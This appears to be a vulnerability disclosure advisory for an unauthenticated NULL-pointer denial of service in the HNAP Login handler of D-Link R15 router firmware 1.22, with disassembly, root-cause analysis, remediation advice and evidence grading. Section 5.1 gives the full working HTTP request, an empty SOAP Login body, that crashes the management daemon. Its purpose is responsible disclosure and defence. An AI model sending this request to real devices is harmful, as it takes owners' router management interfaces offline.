# Unauthenticated denial of service in the HNAP `Login` action (D-Link R15, firmware 1.22)

**Proposed CWE:** CWE-476 — NULL Pointer Dereference
**Vector:** unauthenticated, adjacent network (LAN-side HTTPS management port)
**Affected component:** `bin/httpd`, HNAP handler at `0x47b918` (dispatched from `0x47c1c0`)
**Disclosure state:** submitted to VulDB (a CNA) on 2026-11-30 as
[VDB submit 1123531](https://vuldb.com/submit/1123531), status "Received". No CVE ID
assigned at the time of writing. Updated here when that changes.

## 1. Summary

`POST /DHMAPI/` dispatches three HNAP actions before it checks for a session:
`GetDeviceSettings`, `Login` and `Logout`. The `Login` handler initialises a slot
for each expected body field to `NULL` and only assigns a slot when the
corresponding key appears in the request. A body with no elements leaves all
three slots `NULL`, and the handler dereferences them without a check:

```
0x47baa4  jal  strcmp      ; strcmp(NULL, "request")
0x47bab4  jal  strlen      ; strlen(NULL)
```

The guest faults on the first of these and `httpd` terminates. One request, no
cookie, no `API-AUTH` header, no credentials.

This is a NULL dereference, not memory corruption: `strcmp`/`strlen` read and do
not write, so the fault is a read of address `0x0`.

## 2. Affected product and version

| Field | Value |
|---|---|
| Vendor / product | D-Link R15 (EAGLE PRO AI AX1500) |
| Hardware | REVA / A1 |
| Firmware | 1.22.01 |
| Vendor download | `https://support.dlink.com/resource/PRODUCTS/R15/FIRMWARE/R15_REVA_FIRMWARE_v1.22.zip` |
| Image inside the ZIP | `R15A1_FW122B01.bin` |
| Image SHA-256 | `e681760565d435a0d8773a2dcf378b8cc892d6374bd83553f264094253d3c9c2` |
| `bin/httpd` SHA-256 | `b070d93dda48a24786f9fa5f8f2af2b5c9c8003c8de4e665a218b95880d95a74` |
| `bin/httpd` size | 917,744 bytes, MIPS32 big-endian, stripped |
| Port | 443/tcp (plain HTTP on 80 answers `301` to HTTPS) |

Only v1.22 was tested. The same handler shape is worth checking in earlier
releases; that check was not performed and is not claimed.

## 3. Why the request is dispatched before authentication

The HNAP dispatch table sits at vaddr `0x4ed9b0` (file offset `0xdd9b0`, since
`.data` maps vaddr `0x4ed000` to offset `0xdd000`). It holds 206 records of 24
bytes, `{name@0, flag@4, post_handler@8, get_handler@12, p3@16, p4@20}`. Reading
the table and resolving the three names whose `flag` is zero:

| `flag` | action | POST handler |
|---|---|---|
| 0 | `GetDeviceSettings` | `0x46f830` |
| 0 | `Login` | `0x47c1c0` |
| 0 | `Logout` | `0x47c7f0` |

The other 203 records carry `flag == 1`; those are the actions the session check
covers. `flag == 0` means the record is dispatched without one — which is correct
for a login action, and is exactly why its input handling has to be robust.

## 4. Root cause

`0x47b918` walks the parsed `{key, value}` pairs. All three slots start at zero
and are written only on a key match:

```
0x47b9f8  move  $s7, $zero      ; LoginPassword slot = NULL
0x47b9fc  move  $s5, $zero      ; Username slot      = NULL
0x47ba00  move  $s6, $zero      ; Action slot        = NULL

0x47ba18  jal   0x4dc910        ; strcmp(key, "Action")
0x47ba2c  lw    $s6, ($s0)      ; assigned only on match
0x47ba30  jal   0x4dc910        ; strcmp(key, "Username")
0x47ba44  lw    $s5, ($s0)
0x47ba48  jal   0x4dc910        ; strcmp(key, "LoginPassword")
0x47ba58  lw    $s7, ($s0)
```

An empty `<Login/>` contains no keys, the loop body never runs, and the slots stay
`NULL`. The dereferences that follow have no null check:

```
0x47baa0  move  $a0, $s6        ; Action value = NULL
0x47baa4  jal   0x4dc910        ; strcmp(NULL, "request")   <-- fault here
0x47bab4  jal   0x4dbfb0        ; strlen($s5)   Username = NULL
0x47bac8  jal   0x4dbf40        ; strstr($s5, "0A2326B60AB94BC")
```

The `LoginPassword` slot (`$s7`) is not dereferenced before the fault, which
predicts that a body missing only that field survives while a body missing
either of the other two does not. Section 5.3 measures that prediction.

## 5. Proof of concept

[`poc/poc_login_dos.py`](poc/poc_login_dos.py) sends three requests over TLS and
reports liveness after each.

### 5.1 The request

```http
POST /DHMAPI/ HTTP/1.0
Host: <device>
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://purenetworks.com/HNAP1/Login"
API-Action: Login
Content-Length: 300

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
<soap:Body><Login xmlns="http://purenetworks.com/HNAP1/"></Login></soap:Body>
</soap:Envelope>
```

No `Cookie` and no `API-AUTH`. Plain HTTP is not an option: port 80 answers
`301 Location: https://…/`, so the request must go over 443.

### 5.2 Result, with controls

| step | request | response | daemon after |
|---|---|---|---|
| control | `GetDeviceSettings` | `200 OK`, 7,112 bytes | alive |
| control | `Login` + `Action` + `Username` + `LoginPassword` | `200 OK`, returns `Challenge`/`Cookie` | alive |
| exploit | `Login`, empty body | no response | **gone** |

Both controls share the same channel and the same TLS stack as the exploit, so
the only variable between a `200` and a dead daemon is the body shape.

The crash is confirmed in the daemon's own output:

```
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
```

### 5.3 Field-combination boundary

Each body was sent against a freshly started daemon:

| fields present | result | daemon |
|---|---|---|
| none | no response | **gone** |
| `Action` only | no response | **gone** |
| `Username` only | no response | **gone** |
| `Action` + `Username` | `401` | alive |
| `Action` + `LoginPassword` | no response | **gone** |
| `Username` + `LoginPassword` | no response | **gone** |

The boundary falls exactly where the disassembly predicts: either `Action` or
`Username` missing is fatal, `LoginPassword` missing is not.

### 5.4 Repeatability

Eight consecutive control-then-exploit rounds, each against a freshly restarted
daemon: **control survived 8/8, exploit killed the daemon 8/8.** A single success
would not distinguish this from a slow server.

## 6. Evidence

[`evidence/r15-login-dos.pcap`](evidence/r15-login-dos.pcap) holds all three
connections from section 5.2 in one file, with the two controls included so the
capture carries its own negative result.

| File | Size | SHA-256 |
|---|---|---|
| `evidence/r15-login-dos.pcap` | 20,082 | `99d8a27834fe868648db3dfd32c15f98f851508874fe7e8d95a28bf597262692` |
| `evidence/r15-login-dos.keylog` | 2,868 | `9e604655901ddf46c1c61ec231b8ff5e003c7dfd9e2fab6ccba27995695a3db6` |
| `evidence/r15-login-dos.txt` | 4910 | `6a34c0f733e5c21cfa43b2f95e56e61b4a010262d535692dc2570fb5c2bdbb89` |

The daemon negotiated **TLS 1.3** (`ciphersuite 0x1302`), so the request bodies are
not readable in the bare pcap. `r15-login-dos.keylog` is the client-side
`SSLKEYLOGFILE` from the run that produced the capture and contains only those
session secrets. To read the capture:

```sh
tshark -r evidence/r15-login-dos.pcap \
       -o tls.keylog_file:evidence/r15-login-dos.keylog \
       -Y http.request -T fields -e tcp.stream -e http.request.uri -e http.request.line
```

Expected: exactly three `POST /DHMAPI/` rows, the third with
`Content-Length: 300` and no body fields. The same command also shows that all
three requests carry no `Cookie` and no `API-AUTH` — the unauthenticated claim is
readable off the capture rather than taken on trust.

`evidence/r15-login-dos.txt` is the decrypted transcript, for readers who would
rather not run `tshark`.

**Why a pcap rather than a crash dump.** A capture shows exactly what a network
peer sends and can be replayed against any device running the affected firmware.
A core dump would show one emulated run. No readable MIPS core was available in
any case: the guest faults under `qemu-mips`, which reports
`uncaught target signal 11` and exits.

## 7. Impact

| Scenario | Impact | Confidence |
|---|---|---|
| LAN peer, any firmware default configuration | Management interface down; repeatable at will | Confirmed on the vendor image |
| Continuously repeated | Service held down | **Not demonstrated** — see section 8 |

`httpd` serves the whole management surface — the web UI and the HNAP API — so
its exit is not a partial degradation. The process runs as `root`; the fault
terminates it rather than corrupting anything, which is why this is availability
only and not a stepping stone to execution.

WAN-side reachability was not tested on hardware. No claim is made about it, and
the CVSS proposition below scores the adjacent-network case, not the WAN one.

**Proposed severity.** `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` → **6.5**.
This is a proposal, not a measurement: it follows from the access path
demonstrated in section 5 and from nothing else. If the management interface
turns out to be reachable from the WAN in a default configuration, `AV:N` gives
`7.5`; that variant is not asserted here because no test supports it.

## 8. Limitations

**8.1 No hardware confirmation.** Everything here is a vendor root filesystem
running under `qemu-mips`. The vulnerable code is the shipped binary and the
crash is decided by the request body, but a physical R15 was not tested and the
recovery time on real hardware is unknown.

**8.2 Recovery time is a property of the test harness, not the firmware.** The lab
supervisor polls for a listener every 10 seconds and waits 3 seconds after
starting one. Measured recovery after a single crash ranged 4.7–9.5 s there. On
the device a watchdog and `csmanuds` play this role and were not measured. This is
the one place the report extrapolates, which is why impact duration is stated as
a range from a harness rather than as a device property.

**8.3 Sustained denial of service was not demonstrated.** Each request kills the
daemon independently, so repeating at a rate above the recovery rate should hold
it down. That reasoning was not turned into a measurement; no long-running
suppression test was run. It is not claimed.

**8.4 The faulting instruction was established statically.** Section 4 identifies
`0x47baa4` from the disassembly. It was not confirmed against a core dump, because
none was produced.

**8.5 Same binary family as CVE-2026-138165, different defect.** That record covers
an authenticated command injection in `/flupl/nodered` in this firmware; see
section 9.

## 9. Relationship to CVE-2026-138165

| | CVE-2026-138165 | This report |
|---|---|---|
| Path | `/flupl/nodered` upload | `POST /DHMAPI/`, action `Login` |
| Authentication | needs a session cookie (obtainable from `Login` without credentials) | **none** |
| CWE | CWE-78 command injection | CWE-476 NULL pointer dereference |
| Effect | arbitrary command as `root` | daemon exits |
| Fix | quote or vectorise the `_exec_cmd` argument | null-check the three field slots |

Fixing either one leaves the other in place, so the two need separate records.

## 10. Suggested remediation

1. Null-check the three slots after parsing and before dispatch. A missing
   required field should return an HNAP error, not be dereferenced. The required
   set follows from section 5.3: `Action` and `Username`.
2. Put the check in one place after field parsing rather than per-field, so a
   future field cannot reintroduce the same gap.
3. `flag == 0` means "dispatch before the session check". Keep that set as small
   as it is, and treat every handler in it as parsing hostile input — because it
   is the one place in the dispatcher where that is guaranteed to be true.

## 11. Evidence grading

| Claim | Grade | Basis |
|---|---|---|
| `Login` dispatched before the session check | A | Dispatch table read from the firmware; three `flag == 0` records |
| Empty body leaves the slots `NULL` | A | Disassembly at `0x47b9f8`–`0x47ba00` |
| Fault at `strcmp(NULL, "request")` | A (static) | `0x47baa4`; not confirmed against a core dump (§8.4) |
| Unauthenticated remote DoS | A | Three-connection capture with two controls; 8/8 repeatability |
| Field-combination boundary | A | Six bodies, table 5.3 |
| Impact duration on hardware | B | Extrapolated from a lab supervisor (§8.2) |
| Sustained denial of service | **not claimed** | §8.3 |

## Appendix — reproduction environment

The lab was a Docker image carrying the vendor root filesystem under
`qemu-mips`, with the vendor `httpd` started by the vendor `rcS` chain. That
harness is not part of this advisory: it supports the finding, it is not the
finding.

## Appendix — artefacts

| File | Contents |
|---|---|
| `poc/poc_login_dos.py` | three-request reproducer with controls |
| `evidence/r15-login-dos.pcap` | the three connections |
| `evidence/r15-login-dos.keylog` | TLS 1.3 session secrets for that capture |
| `evidence/r15-login-dos.txt` | decrypted transcript |
